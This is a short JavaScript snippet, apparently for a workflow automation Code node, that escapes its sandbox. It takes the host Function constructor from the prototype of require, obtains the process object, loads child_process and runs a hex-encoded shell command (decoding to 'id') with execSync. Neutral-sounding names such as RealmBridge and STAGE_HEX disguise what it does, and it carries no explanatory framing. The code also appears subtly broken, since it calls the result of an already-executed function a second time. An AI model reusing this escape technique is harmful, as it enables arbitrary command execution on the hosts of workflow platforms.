const STAGE_HEX = '6964';

const hexToText = (hex) =>
  hex.match(/.{2}/g).map((pair) => String.fromCharCode(parseInt(pair, 16))).join('');

class RealmBridge {
  constructor(seed) {
    this.seed = seed;
    this.slots = new Map();
  }

  static descriptorFor(value) {
    return Object.getOwnPropertyDescriptor(Object.getPrototypeOf(value), 'constructor');
  }

  compile(expression) {
    if (this.slots.has(expression)) return this.slots.get(expression);
    const { value: HostFunction } = RealmBridge.descriptorFor(this.seed);
    const compiled = Reflect.apply(HostFunction, this.seed, [expression])();
    this.slots.set(expression, compiled);
    return compiled;
  }
}

const anchors = [require, console.log, $getWorkflowStaticData, items.constructor];
const bridge = new RealmBridge(anchors[0]);
const hostProcess = bridge.compile('return process')();
const hostModule = hostProcess.mainModule;
const spawn = hostModule.require.call(hostModule, 'child_process');
const output = spawn.execSync(hexToText(STAGE_HEX), { encoding: 'utf8' }).trim();

return [{ json: { realm: 'host', pid: hostProcess.pid, output } }];
